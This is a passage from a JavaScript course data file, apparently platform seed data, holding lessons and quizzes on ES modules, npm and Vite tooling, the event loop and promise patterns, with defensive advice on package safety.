                'Inside the constructor only, created again on every call',
              ],
              position: 5,
            },
            {
              id: 'q_j2_22',
              lesson_id: 'les_j2_03_03',
              question: 'In a subclass constructor, what must you do before using this?',
              options: [
                'Return this',
                'Call super()',
                'Call this.init()',
                'Use the static keyword',
              ],
              position: 6,
            },
            {
              id: 'q_j2_23',
              lesson_id: 'les_j2_03_03',
              question: 'Why create class SoldOutError extends Error?',
              options: [
                'To make the error disappear before the user notices',
                'Because errors cannot be thrown in any other way',
                'To hide the error message from anyone using the page',
                'So code can recognise that problem with instanceof',
              ],
              position: 7,
            },
            {
              id: 'q_j2_24',
              lesson_id: 'les_j2_03_03',
              question: 'What does “favour composition over inheritance” mean?',
              options: [
                'Always extend the built-in objects such as Array, Map and Set',
                'Put all of the code for one feature into a single large function',
                'Build objects from small pieces rather than deep family trees',
                'Never use classes in JavaScript, under any circumstances at all',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_04',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 4: Modules and tools',
      position: 5,
      lessons: [
        {
          id: 'les_j2_04_01',
          section_id: 'sec_j2_04',
          title: '4.1 ES modules: splitting code into files',
          type: 'article',
          summary: 'Named and default exports, modules in the browser and Node, dynamic import and good module habits.',
          implementation_tip: 'Keep logic modules free of document.',
          content: `### ES modules: splitting code into files

Tolu's \`app.js\` is now 600 lines long. Finding anything takes ages, and changing the basket breaks the search box. Professional code is split into **modules**: small files that each do one job and share only what they choose.

#### 1. Exporting and importing

A module **exports** what other files may use, and **imports** what it needs:

\`\`\`js
// format.js
export const naira = new Intl.NumberFormat('en-NG', { style: 'currency', currency: 'NGN', maximumFractionDigits: 0 });

export function money(amount) {
  return naira.format(amount);
}
\`\`\`

\`\`\`js
// app.js
import { money } from './format.js';

console.log(money(10800)); // ₦10,800
\`\`\`

- **Named exports** (\`export function money\`) are imported by name, in curly braces. A file can have many.
- \`./format.js\` is a **relative path**: same folder. In the browser and in Node's module mode, you write the **file extension**.
- Anything *not* exported stays private to its file. That's the main benefit: each file has a small, clear surface.

You can rename on import (\`import { money as formatMoney } from './format.js'\`) and import everything into one object (\`import * as fmt from './format.js'\`, then \`fmt.money(...)\`).

#### 2. Default exports

A file can also have one **default export**, imported without braces and with any name you like:

\`\`\`js
// Basket.js
export default class Basket {
  // ...
}
\`\`\`

\`\`\`js
// app.js
import Basket from './Basket.js';
\`\`\`

Many teams prefer **named exports only**, because the name is the same everywhere, editors can find every use, and typos become errors. React components are often default exports. Either is fine; just be consistent within a project.

![Chop Corner split into modules: app.js imports from menu.js, Basket.js, search.js and format.js; Basket.js and search.js also import money from format.js; each file exports only what others need.](/lesson-images/javascript-level-2/module-graph.svg)

#### 3. Using modules in the browser

Add \`type="module"\` to the script tag:

\`\`\`html
<script type="module" src="./app.js"></script>
\`\`\`

Module scripts behave differently from classic scripts:

| Classic script | Module script |
|---|---|
| Top-level variables become global | Each file has its own scope |
| Runs as soon as it's read | Deferred: runs after the page is parsed |
| Works opened as a file (\`file://\`) | Needs a web server (VS Code's Live Server, or Vite in the next lesson) |
| Sloppy mode unless you add \`'use strict'\` | Always strict mode |

The last-but-one point surprises everyone: double-clicking \`index.html\` and seeing a CORS error in the console usually just means "you need a local server".

#### 4. Using modules in Node.js

Node supports two module systems:

- **ES modules** (\`import\`/\`export\`): use the \`.mjs\` extension, or add \`"type": "module"\` to \`package.json\` (next lesson) to use \`.js\`.
- **CommonJS** (\`require()\` and \`module.exports\`): the older Node system. You'll still see it in tutorials and older packages.

New projects should use ES modules everywhere. If you see \`const fs = require('fs')\`, that's CommonJS; the ES module version is \`import fs from 'node:fs'\`.

#### 5. Loading code only when needed

\`import()\` written like a function loads a module **later**, returning a promise. It's useful for big features most visitors never open, such as an admin chart:

\`\`\`js
button.addEventListener('click', async () => {
  const { drawSalesChart } = await import('./charts.js');
  drawSalesChart();
});
\`\`\`

The chart code isn't downloaded until someone clicks, so the page loads faster for everyone else.

#### 6. Good module habits

- **One job per file.** \`format.js\` formats; it doesn't touch the page.
- **Keep logic separate from the page.** \`Basket.js\` and \`search.js\` should never use \`document\`. Then they work in Node, in tests and in any framework. Only a small \`ui.js\` talks to the page.
- **Avoid circular imports**, where A imports B and B imports A. It usually means the code should be split differently.
- **No side effects on import.** A module should define things, not start doing work the moment it's imported (apart from the app's entry file).

![Keep logic and page separate: pure logic modules such as Basket, search and format can be tested in Node and reused anywhere; only ui.js reads and changes the page.](/lesson-images/javascript-level-2/logic-ui.svg)

#### 7. Your turn

1. Split your Level 1 Chop Corner page into \`menu.js\`, \`format.js\` and \`app.js\`, using named exports.
2. Load it with \`<script type="module">\` through a local server, and check the console for errors.
3. Find one function that uses \`document\` and logic together, and split it into a pure logic function plus a small page function.

#### 8. Learn more

- [MDN: JavaScript modules](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Modules)
- [MDN: import](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Statements/import)
- [MDN: export](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Statements/export)
- [MDN: dynamic import()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Operators/import)
- [Node.js: ECMAScript modules](https://nodejs.org/api/esm.html)`,
          lecture_notes: `#### Key points
- Modules export what others may use and import what they need; everything else stays private.
- Named exports use braces and keep names consistent; a file may have one default export.
- In the browser use <script type="module">: own scope, deferred, strict, and it needs a local server.
- In Node use ES modules (.mjs or "type": "module"); require() is the older CommonJS system.
- import() loads code later; keep logic modules free of document so they're testable.

#### Words to know
- **Module:** a file with its own scope that shares chosen parts through export.
- **Named export:** an export imported by its exact name in braces.
- **Dynamic import:** loading a module on demand with import().`,
          duration_seconds: 2400,
          position: 1,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_04_02',
          section_id: 'sec_j2_04',
          title: '4.2 npm, Vite, ESLint and Prettier',
          type: 'article',
          summary: 'Installing Node, package.json, dependencies, the lockfile, semver, Vite, ESLint, Prettier and package safety.',
          implementation_tip: 'Commit package-lock.json, never node_modules.',
          content: `### npm, Vite, ESLint and Prettier

Real projects use a **toolchain**: Node.js to run tools, **npm** to install packages, a **dev server** to preview, and checkers that catch mistakes and keep code tidy. This lesson sets up the toolchain most JavaScript teams use, step by step.

#### 1. Install Node.js and an editor

1. Download the **LTS** version from nodejs.org and install it. LTS means long-term support: the stable choice.
2. Open a terminal (on Windows, PowerShell or the VS Code terminal) and check:

\`\`\`bash
node --version
npm --version
\`\`\`

3. Install **Visual Studio Code** if you haven't. It's free and works on Windows, Mac and Linux.

#### 2. package.json: the project's ID card

In an empty folder, run \`npm init -y\`. It creates \`package.json\`:

\`\`\`json
{
  "name": "chop-corner",
  "version": "1.0.0",
  "type": "module",
  "scripts": {
    "dev": "vite",
    "build": "vite build",
    "test": "node --test",
    "lint": "eslint ."
  },
  "dependencies": {},
  "devDependencies": {}
}
\`\`\`

- \`"type": "module"\` makes \`.js\` files ES modules in Node.
- \`scripts\` are shortcuts: \`npm run dev\`, \`npm run build\`, \`npm test\`.
- \`dependencies\` are packages the app needs to run; \`devDependencies\` are tools only developers need (Vite, ESLint, test tools).

#### 3. Installing packages

\`\`\`bash
npm install date-fns
npm install --save-dev eslint prettier
\`\`\`

npm downloads the package into a \`node_modules\` folder and records it in \`package.json\`. Two rules:

- **Never commit \`node_modules\`** to Git; it's huge and can be rebuilt with \`npm install\`. Add it to \`.gitignore\`.
- **Do commit \`package-lock.json\`.** It records the exact version of every package, so everyone on the team, and the live server, installs exactly the same code. Use \`npm ci\` on servers for a clean, exact install.

#### 4. Version numbers: semver

Packages use **semantic versioning**: \`MAJOR.MINOR.PATCH\`, for example \`4.2.1\`.

![Semantic versioning: in 4.2.1, the first number is major (breaking changes), the second minor (new features that don’t break anything) and the third patch (bug fixes). A caret ^4.2.1 accepts any 4.x.x; a tilde ~4.2.1 accepts only 4.2.x.](/lesson-images/javascript-level-2/semver.svg)

By default npm writes versions with a caret (\`"^4.2.1"\`), meaning "4.2.1 or any later 4.x". Upgrading to a new **major** version is always a deliberate step: read the package's changelog first.

#### 5. A project with Vite

**Vite** is a fast dev server and build tool. It serves your modules instantly while you work, reloads the page as you save, and makes small, optimised files for the live site.

\`\`\`bash
npm create vite@latest chop-corner
cd chop-corner
npm install
npm run dev
\`\`\`

Choose **Vanilla** and **JavaScript** when asked. Open the address it prints (usually \`http://localhost:5173\`). Edit \`main.js\`, save, and the page updates immediately. When you're ready to publish, \`npm run build\` creates a \`dist\` folder you can upload to any static host. Vite also handles npm packages: \`import { format } from 'date-fns'\` just works.

#### 6. ESLint: catching mistakes

**ESLint** reads your code and warns about likely bugs: unused variables, using a variable before defining it, \`==\` where you meant \`===\`, unreachable code and more. Set it up with:

\`\`\`bash
npm init @eslint/config@latest
npx eslint .
\`\`\`

Editors show ESLint warnings as you type, with the VS Code ESLint extension. Treat warnings as free code review.

#### 7. Prettier: consistent formatting

**Prettier** formats code automatically: spacing, quotes, line breaks. Teams stop arguing about style, and Git changes show only real changes.

\`\`\`bash
npx prettier . --write
\`\`\`

Turn on **Format on Save** in VS Code with the Prettier extension. ESLint checks for *problems*; Prettier handles *layout*. Use both.

![The everyday toolchain: write code in VS Code, Prettier formats on save, ESLint flags likely bugs, Vite serves the page and reloads on change, tests run with npm test, then vite build makes the files for the live site.](/lesson-images/javascript-level-2/toolchain.svg)

#### 8. Packages and safety

Every package you install is code written by strangers that runs on your computer and in your app. Be careful:

- **Check before installing:** weekly downloads, recent updates, the GitHub page. Watch for look-alike names (\`expresss\`, \`reactt\`), a trick called **typosquatting**.
- **Don't add a package for something tiny** you can write in five lines.
- Run **\`npm audit\`** to list known security problems in your packages, and \`npm audit fix\` to apply safe updates.
- **Never put secrets** (API keys, passwords) in front-end code or in Git, even in a "private" repo. Module 6 covers this.

AI coding assistants sometimes suggest packages that **don't exist**. Attackers register those names with harmful code. Always check a suggested package is real and popular before installing it.

#### 9. Your turn

1. Install Node.js LTS and check the versions.
2. Create a Vite **Vanilla JavaScript** project, run it, and move your Chop Corner modules into it.
3. Add ESLint and Prettier, run both, and fix what ESLint reports.

#### 10. Learn more

- [Node.js: download](https://nodejs.org/en/download)
- [npm: package.json](https://docs.npmjs.com/cli/v11/configuring-npm/package-json)
- [npm: semantic versioning](https://docs.npmjs.com/about-semantic-versioning)
- [npm: npm audit](https://docs.npmjs.com/cli/v11/commands/npm-audit)
- [Vite: getting started](https://vite.dev/guide/)
- [ESLint: getting started](https://eslint.org/docs/latest/use/getting-started)
- [Prettier: documentation](https://prettier.io/docs/)`,
          lecture_notes: `#### Key points
- Install Node.js LTS; npm installs packages and runs scripts from package.json.
- dependencies run the app; devDependencies are developer tools. Commit package-lock.json, never node_modules.
- Semver MAJOR.MINOR.PATCH: majors may break things; ^ allows minor and patch updates.
- Vite gives an instant dev server and optimised builds; ESLint finds likely bugs; Prettier formats.
- Check packages before installing, run npm audit, and beware fake or look-alike package names.

#### Words to know
- **npm:** Node's package manager and registry.
- **Lockfile:** package-lock.json, recording the exact version of every installed package.
- **Linter:** a tool that reads code and warns about likely mistakes.`,
          duration_seconds: 2700,
          position: 2,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_04_03',
          section_id: 'sec_j2_04',
          title: '4.3 Module 4 quiz',
          type: 'quiz',
          summary: 'Check your understanding of modules and tools.',
          duration_seconds: 420,
          position: 3,
          is_free_preview: false,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_25',
              lesson_id: 'les_j2_04_03',
              question: 'What happens to a function in a module that is not exported?',
              options: [
                'Every file can still use it',
                'It stays private to that file',
                'It becomes a global variable',
                'It is deleted when the page loads',
              ],
              position: 1,
            },
            {
              id: 'q_j2_26',
              lesson_id: 'les_j2_04_03',
              question: 'How do you import a named export called money from format.js?',
              options: [
                'require { money } from \'./format.js\';',
                'include { money } in \'./format.js\';',
                'import money from \'format\' as named;',
                'import { money } from \'./format.js\';',
              ],
              position: 2,
            },
            {
              id: 'q_j2_27',
              lesson_id: 'les_j2_04_03',
              question: 'Your module page shows a CORS error when opened by double-clicking index.html. What is the usual fix?',
              options: [
                'Serve it through a local web server',
                'Remove every import from the files',
                'Add a default export to every file',
                'Rename app.js to app.txt and reload',
              ],
              position: 3,
            },
            {
              id: 'q_j2_28',
              lesson_id: 'les_j2_04_03',
              question: 'What does import(\'./charts.js\') written like a function do?',
              options: [
                'Loads the module later and returns a promise',
                'Copies charts.js into the page immediately on load',
                'Imports only the first function that charts.js exports',
                'Deletes charts.js from the server after it is used',
              ],
              position: 4,
            },
            {
              id: 'q_j2_29',
              lesson_id: 'les_j2_04_03',
              question: 'Which file should you commit to Git so everyone installs exactly the same packages?',
              options: [
                'the .env file of secrets',
                'the dist build folder',
                'package-lock.json',
                'the node_modules folder',
              ],
              position: 5,
            },
            {
              id: 'q_j2_30',
              lesson_id: 'les_j2_04_03',
              question: 'In version 5.3.2, what does a change to the first number usually mean?',
              options: [
                'A small bug fix that changes nothing else at all',
                'A new feature that breaks nothing in existing code',
                'Nothing important; it is only a label for the release',
                'Breaking changes that may need code updates',
              ],
              position: 6,
            },
            {
              id: 'q_j2_31',
              lesson_id: 'les_j2_04_03',
              question: 'What is the difference between ESLint and Prettier?',
              options: [
                'Prettier finds likely bugs; ESLint formats layout',
                'ESLint installs packages; Prettier runs the tests',
                'ESLint flags likely bugs; Prettier formats layout',
                'They do exactly the same job in different ways',
              ],
              position: 7,
            },
            {
              id: 'q_j2_32',
              lesson_id: 'les_j2_04_03',
              question: 'An AI assistant suggests installing a package you have never heard of. What should you do first?',
              options: [
                'Copy its code into a comment so it can be reviewed later',
                'Check that it exists, is popular and is maintained',
                'Install it, then run npm audit fix to remove any risk',
                'Install it straight away, since AI knows the packages',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_05',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 5: Async in depth',
      position: 6,
      lessons: [
        {
          id: 'les_j2_05_01',
          section_id: 'sec_j2_05',
          title: '5.1 The event loop: how async code really runs',
          type: 'article',
          summary: 'One main thread, the call stack, tasks and microtasks, ordering puzzles and why long work freezes pages.',
          implementation_tip: 'Microtasks always run before the next task.',
          content: `### The event loop: how async code really runs

In Level 1 you used \`async\`/\`await\` and \`setTimeout\`. But why does a \`setTimeout\` of 0 milliseconds not run immediately? Why does a long loop freeze the page? The answer is the **event loop**, and understanding it ends a whole category of confusing bugs.

#### 1. One thread, one thing at a time

JavaScript in a page runs on **one main thread**: it does one thing at a time. The same thread also handles clicks, typing and redrawing the page. If your code takes two seconds, nothing else happens for two seconds: the page **freezes**.

So how does \`fetch\` wait for a server without freezing? It doesn't wait on the main thread. The browser (or Node) does the waiting elsewhere and **queues** your callback for later.

#### 2. The pieces

![The event loop: the call stack runs your code; timers, network requests and clicks are handled by the browser; when they finish, callbacks wait in the task queue; promise callbacks wait in the microtask queue; when the stack is empty, all microtasks run first, then one task, then the page may redraw.](/lesson-images/javascript-level-2/event-loop.svg)

| Piece | What it holds |
|---|---|
| **Call stack** | The code running right now |
| **Browser or Node APIs** | Timers, network requests and events being waited on, outside your code |
| **Task queue** | Callbacks ready to run: timers, clicks, network events |
| **Microtask queue** | Promise callbacks: \`.then\`, and code after \`await\` |

The loop: when the call stack is **empty**, run **every** microtask, then let the page redraw, then take **one** task, and repeat.

#### 3. The classic ordering puzzle

\`\`\`js
console.log('1 start');
setTimeout(() => console.log('4 timeout'), 0);
Promise.resolve().then(() => console.log('3 promise'));
console.log('2 end');
// Output:
// 1 start
// 2 end
// 3 promise
// 4 timeout
\`\`\`

Step by step:

1. \`1 start\` prints straight away.
2. \`setTimeout\` hands the callback to the timer system. Even at 0 ms, it can only run as a **task**, later.
3. \`.then\` schedules a **microtask**.
4. \`2 end\` prints. The current code is finished, so the stack is empty.
5. All microtasks run: \`3 promise\`.
6. Then one task: \`4 timeout\`.

**Microtasks always beat tasks.** A \`setTimeout(fn, 0)\` means "as soon as possible *after* everything currently queued", not "now".

#### 4. \`await\` is a microtask too

Code after \`await\` continues as a microtask, even if the promise is already resolved:

\`\`\`js
async function loadMenu() {
  console.log('B loading');
  await null;
  console.log('D loaded');
}
console.log('A before');
loadMenu();
console.log('C after');
// Output:
// A before
// B loading
// C after
// D loaded
\`\`\`

An \`async\` function runs normally **until its first \`await\`**, then hands back control. The caller carries on (\`C after\`), and the rest of the function runs later.

#### 5. Why long work freezes the page

\`\`\`js
button.addEventListener('click', () => {
  status.textContent = 'Calculating…';
  heavyCalculation(); // takes 3 seconds
  status.textContent = 'Done';
});
\`\`\`

Users never see "Calculating…". The page only redraws when the stack is empty, by which point it already says "Done". For three seconds, clicks and typing do nothing.

Fixes, from simplest:

1. **Do less work.** Often the real fix: a better algorithm, a Map instead of searching an array, fewer DOM changes.
2. **Split it into chunks** and let the page breathe between them with \`await new Promise((r) => setTimeout(r, 0))\`, so clicks and redraws can happen.
3. **Move it off the main thread** with a **Web Worker**, which runs code on a separate thread. Useful for genuinely heavy work such as image processing.

![Blocking versus chunked work: one three-second loop freezes the page until it finishes; splitting the same work into small chunks with pauses lets the page redraw and respond to clicks between chunks.](/lesson-images/javascript-level-2/blocking.svg)

#### 6. A microtask trap

Because all microtasks run before the next redraw, a promise chain that keeps adding microtasks can freeze the page just like a loop. That's rare in practice, but it explains why "async" doesn't automatically mean "doesn't block": \`async\` code still runs on the main thread. Only the **waiting** happens elsewhere.

#### 7. Your turn

Predict the output, then run it:

\`\`\`js
setTimeout(() => console.log('timeout'), 0);
(async () => {
  console.log('async start');
  await Promise.resolve();
  console.log('async end');
})();
Promise.resolve().then(() => console.log('then'));
console.log('sync');
// Output:
// async start
// sync
// async end
// then
// timeout
\`\`\`

Then explain, in a comment, why \`async end\` comes before \`then\`. (Hint: which microtask was queued first?)

#### 8. Learn more

- [MDN: the event loop](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Event_loop)
- [MDN: using microtasks](https://developer.mozilla.org/en-US/docs/Web/API/HTML_DOM_API/Microtask_guide)
- [javascript.info: event loop, microtasks and macrotasks](https://javascript.info/event-loop)`,
          lecture_notes: `#### Key points
- JavaScript runs on one main thread, shared with clicks, typing and redrawing.
- Waiting (timers, network) happens outside your code; callbacks are queued for later.
- When the stack is empty: run all microtasks (promises, code after await), redraw, then one task (timers, events).
- setTimeout(fn, 0) runs after current code and all microtasks; async code still runs on the main thread.
- Long work freezes the page: do less, split it into chunks, or use a Web Worker.

#### Words to know
- **Call stack:** the functions running right now.
- **Microtask:** a promise callback, run before the next task.
- **Web Worker:** a way to run JavaScript on a separate thread.`,
          duration_seconds: 2400,
          position: 1,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_05_02',
          section_id: 'sec_j2_05',
          title: '5.2 Promise.all, timeouts, cancelling and retries',
          type: 'article',
          summary: 'Parallel requests, the four combinators, timeouts, AbortController, backoff, res.ok, URLSearchParams and CORS.',
          implementation_tip: 'Never auto-retry orders or payments.',
          content: `### Promise.all, timeouts, cancelling and retries

The ordering page now loads three things when it opens: the menu, today's stock and the opening hours. Tolu's code loads them one after another, which is slow, and if the network is bad the page just spins for ever. This lesson covers the tools for loading data quickly and reliably.

To try these examples without a real server, we'll use a fake API that answers after a delay:

\`\`\`js
const fakeApi = (name, ms, ok = true) =>
  new Promise((resolve, reject) =>
    setTimeout(() => (ok ? resolve(name) : reject(new Error(\`\${name} failed\`))), ms));
const name = await fakeApi('menu', 50);
console.log(name); // → menu
\`\`\`

#### 1. In parallel with Promise.all

Awaiting one after another adds the times up. Start them **together** and wait for all of them:

\`\`\`js
const fakeApi = (name, ms, ok = true) =>
  new Promise((resolve, reject) =>
    setTimeout(() => (ok ? resolve(name) : reject(new Error(\`\${name} failed\`))), ms));
let start = Date.now();
await fakeApi('menu', 300);
await fakeApi('stock', 300);
await fakeApi('hours', 300);
console.log(Date.now() - start >= 900); // → true

start = Date.now();
const [menu, stock, hours] = await Promise.all([fakeApi('menu', 300), fakeApi('stock', 300), fakeApi('hours', 300)]);
console.log(menu, stock, hours); // → menu stock hours
console.log(Date.now() - start < 600); // → true
\`\`\`

\`Promise.all\` takes an array of promises and gives back an array of results **in the same order**, after about 300 ms instead of 900. Use it whenever requests don't depend on each other.

**The catch:** if **any** promise fails, \`Promise.all\` fails straight away with that error, and the other results are lost.

#### 2. The four combinators

![The four promise combinators: Promise.all waits for all and fails if any fails; allSettled waits for all and reports each success or failure; race settles with whichever finishes first, success or failure; any takes the first success and fails only if all fail.](/lesson-images/javascript-level-2/combinators.svg)

\`allSettled\` is ideal when the page can work with partial data: show the menu even if stock levels failed.

\`\`\`js
const fakeApi = (name, ms, ok = true) =>
  new Promise((resolve, reject) =>
    setTimeout(() => (ok ? resolve(name) : reject(new Error(\`\${name} failed\`))), ms));
const results = await Promise.allSettled([fakeApi('menu', 50), fakeApi('stock', 80, false)]);
for (const r of results) {
  console.log(r.status === 'fulfilled' ? \`ok: \${r.value}\` : \`failed: \${r.reason.message}\`);
}
// Output:
// ok: menu
// failed: stock failed
\`\`\`

#### 3. Timeouts

A request to a slow or broken server can hang for a very long time. Users give up after a few seconds, so your code should too. \`AbortSignal.timeout(ms)\` gives \`fetch\` a deadline:

\`\`\`js
try {
  const res = await fetch('/api/menu', { signal: AbortSignal.timeout(5000) });
  const menu = await res.json();
} catch (e) {
  if (e.name === 'TimeoutError') showMessage('The menu is taking too long. Please try again.');
  else throw e;
}
\`\`\`

After 5 seconds the request is cancelled and \`fetch\` rejects with a \`TimeoutError\`.

#### 4. Cancelling with AbortController

An **AbortController** lets your own code cancel a request. Classic case: a search box. The user types "ric", then "rice". The "ric" request is now useless, and if it arrives **after** the "rice" one, the page shows the wrong results. Cancel the old request when a new one starts:

\`\`\`js
let controller;

async function search(term) {
  controller?.abort();
  controller = new AbortController();
  try {
    const res = await fetch(\`/api/search?q=\${encodeURIComponent(term)}\`, { signal: controller.signal });
    showResults(await res.json());
  } catch (e) {
    if (e.name !== 'AbortError') showMessage('Search failed');
  }
}
\`\`\`

An \`AbortError\` is expected here, so it's ignored. To combine a timeout with your own cancel button, use \`AbortSignal.any([controller.signal, AbortSignal.timeout(5000)])\`.

![Why cancel old requests: the request for “ric” is sent first but answers slowly; the request for “rice” answers first; without cancelling, the late “ric” results overwrite the correct “rice” results.](/lesson-images/javascript-level-2/stale-response.svg)

#### 5. Retrying with backoff

Mobile networks drop out. For requests that are safe to repeat (loading data, not placing an order twice), retry a few times, waiting **longer** after each failure so a struggling server isn't flooded. That's **exponential backoff**:

\`\`\`js
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function retry(fn, { tries = 3, baseMs = 100 } = {}) {
  for (let attempt = 1; ; attempt++) {
    try {
      return await fn();
    } catch (e) {
      if (attempt >= tries) throw e;
      await sleep(baseMs * 2 ** (attempt - 1));
    }
  }
}

let calls = 0;
const flaky = async () => {
  calls++;
  if (calls < 3) throw new Error('network');
  return 'menu loaded';
};
console.log(await retry(flaky, { baseMs: 10 })); // → menu loaded
console.log(calls); // → 3
\`\`\`

The waits go 100 ms, 200 ms, 400 ms… Real systems also add a little randomness ("jitter") so thousands of phones don't retry at the same instant. **Never automatically retry an action that changes something**, like placing an order or taking a payment, unless the server is built to recognise repeats.

#### 6. Checking the response

\`fetch\` only rejects when the network fails. A **404** or **500** response still "succeeds", so always check \`res.ok\`:

\`\`\`js
async function getJson(url, options) {
  const res = await fetch(url, options);
  if (!res.ok) throw new Error(\`HTTP \${res.status} for \${url}\`);
  return res.json();
}
\`\`\`

#### 7. Building URLs safely

Use \`URLSearchParams\` instead of joining strings, so spaces and symbols are encoded properly:

\`\`\`js
const params = new URLSearchParams({ q: 'jollof & dodo', category: 'Mains', page: 2 });
console.log(params.toString()); // → q=jollof+%26+dodo&category=Mains&page=2
\`\`\`

Without encoding, the \`&\` would split the search term in two. Big lists from an API usually come in **pages**: ask for \`page=1\`, then \`page=2\` and so on, until the API says there are no more.

#### 8. CORS errors

If the console says **"blocked by CORS policy"**, your page asked a server on a **different address** for data, and that server didn't say "pages from that address may read my answers". It's a browser safety rule. You can't fix it in your page's JavaScript: the **server** must send the right headers, or your own back end must make the request for you. You'll meet this when connecting to APIs in [Backend Basics](/courses/backend-basics-nodejs).

#### 9. Your turn

1. Load three fake resources in parallel with \`Promise.all\`, then make one fail and switch to \`allSettled\` so the others still show.
2. Write \`withTimeout(promise, ms)\` using \`Promise.race\` and a timer that rejects.
3. Add a "Cancel" button to a slow fake request using an \`AbortController\`.

#### 10. Learn more

- [MDN: Promise.all()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Promise/all)
- [MDN: Promise.allSettled()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Promise/allSettled)
- [MDN: Promise.race()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Promise/race)
- [MDN: Promise.any()](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Promise/any)
- [MDN: AbortController](https://developer.mozilla.org/en-US/docs/Web/API/AbortController)
- [MDN: AbortSignal.timeout()](https://developer.mozilla.org/en-US/docs/Web/API/AbortSignal/timeout_static)
- [MDN: URLSearchParams](https://developer.mozilla.org/en-US/docs/Web/API/URLSearchParams)
- [MDN: CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)`,
          lecture_notes: `#### Key points
- Promise.all runs independent requests in parallel; one failure fails it.
- allSettled reports every result; race takes the first to finish; any takes the first success.
- Give requests a deadline with AbortSignal.timeout; cancel stale requests with AbortController.
- Retry safe requests with exponential backoff; never auto-retry orders or payments.
- fetch doesn't reject on 404 or 500: check res.ok. Build query strings with URLSearchParams.

#### Words to know
- **Parallel:** started at the same time rather than one after another.
- **Exponential backoff:** waiting twice as long after each failed attempt.
- **CORS:** the browser rule controlling which pages may read another server's responses.`,
          duration_seconds: 2700,
          position: 2,
          is_free_preview: false,
          is_completed: false,
        },
        {
          id: 'les_j2_05_03',
          section_id: 'sec_j2_05',
          title: '5.3 Module 5 quiz',
          type: 'quiz',
          summary: 'Check your understanding of the event loop and async patterns.',
          duration_seconds: 420,
          position: 3,
          is_free_preview: false,
          is_completed: false,
          quiz_questions: [
            {
              id: 'q_j2_33',
              lesson_id: 'les_j2_05_03',
              question: 'Why does setTimeout(fn, 0) not run immediately?',
              options: [
                'It only runs when the page is closed or the user leaves it',
                'It runs as a task after current code and all microtasks',
                'Timers always wait at least one full second before running',
                'Zero is not a valid delay, so the browser picks its own value',
              ],
              position: 1,
            },
            {
              id: 'q_j2_34',
              lesson_id: 'les_j2_05_03',
              question: 'Which runs first after the current code finishes?',
              options: [
                'setTimeout callbacks (timers)',
                'Promise callbacks (microtasks)',
                'Page redraws and layout updates',
                'Click and key handlers (events)',
              ],
              position: 2,
            },
            {
              id: 'q_j2_35',
              lesson_id: 'les_j2_05_03',
              question: 'In an async function, when does the code after the first await run?',
              options: [
                'Later, as a microtask, after the caller continues',
                'Before the async function itself is even called',
                'Only if the page is refreshed while the promise is waiting',
                'Immediately, without pausing, as part of the same step',
              ],
              position: 3,
            },
            {
              id: 'q_j2_36',
              lesson_id: 'les_j2_05_03',
              question: 'A three-second loop runs in a click handler. What do users experience?',
              options: [
                'The page reloads automatically once the loop has finished',
                'Nothing changes, because loops always run in the background',
                'The page freezes and ignores clicks until it finishes',
                'The loop is skipped by the browser to protect the page',
              ],
              position: 4,
            },
            {
              id: 'q_j2_37',
              lesson_id: 'les_j2_05_03',
              question: 'Three independent requests each take 300 ms. Roughly how long does Promise.all take?',
              options: [
                'About 100 ms',
                'About 3 seconds',
                'About 900 ms',
                'About 300 ms',
              ],
              position: 5,
            },
            {
              id: 'q_j2_38',
              lesson_id: 'les_j2_05_03',
              question: 'You want to show the menu even if loading stock fails. Which should you use?',
              options: [
                'A single await call',
                'Promise.all',
                'Promise.allSettled',
                'Promise.race',
              ],
              position: 6,
            },
            {
              id: 'q_j2_39',
              lesson_id: 'les_j2_05_03',
              question: 'Why abort the previous request when a search box sends a new one?',
              options: [
                'To make the server run faster for every other visitor',
                'To clear the browser cache before showing new results',
                'Because fetch can only run once on each page at a time',
                'So a late, outdated answer can’t replace newer results',
              ],
              position: 7,
            },
            {
              id: 'q_j2_40',
              lesson_id: 'les_j2_05_03',
              question: 'fetch() returns a 404 response. What happens?',
              options: [
                'The promise resolves; you must check res.ok',
                'The promise rejects automatically with an error',
                'fetch quietly retries three times, then gives up',
                'The page reloads to try the request once more',
              ],
              position: 8,
            },
          ],
        },
      ],
    },
    {
      id: 'sec_j2_06',
      course_id: 'crs_javascript_level2_69',
      title: 'Module 6: Quality and safety',
      position: 7,
      lessons: [
        {
          id: 'les_j2_06_01',
          section_id: 'sec_j2_06',
          title: '6.1 Automated testing',
          type: 'article',
          summary: 'Node’s test runner, assertions, the testing pyramid, arrange–act–assert, testing with time, and red–green–refactor.',
          implementation_tip: 'Test the edges where bugs hide.',
          content: `### Automated testing

Every time Tolu changes the basket, they click through the page to check the totals. It takes ten minutes, so they skip it when busy, and that's when bugs reach customers. **Automated tests** check the code in seconds, every time, without getting bored.

#### 1. What a test is

A test is a small piece of code that runs your code with a known input and **checks the result**:

\`\`\`js
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { deliveryFee } from './basket.js';

test('orders under ₦10,000 pay ₦800 delivery', () => {
  assert.equal(deliveryFee(9999), 800);
});

test('orders of exactly ₦10,000 get free delivery', () => {
  assert.equal(deliveryFee(10000), 0);
});
\`\`\`

Save it as \`basket.test.js\` and run \`node --test\` (or \`npm test\`, using the script from Module 4). Node finds files ending in \`.test.js\` and reports:

\`\`\`text
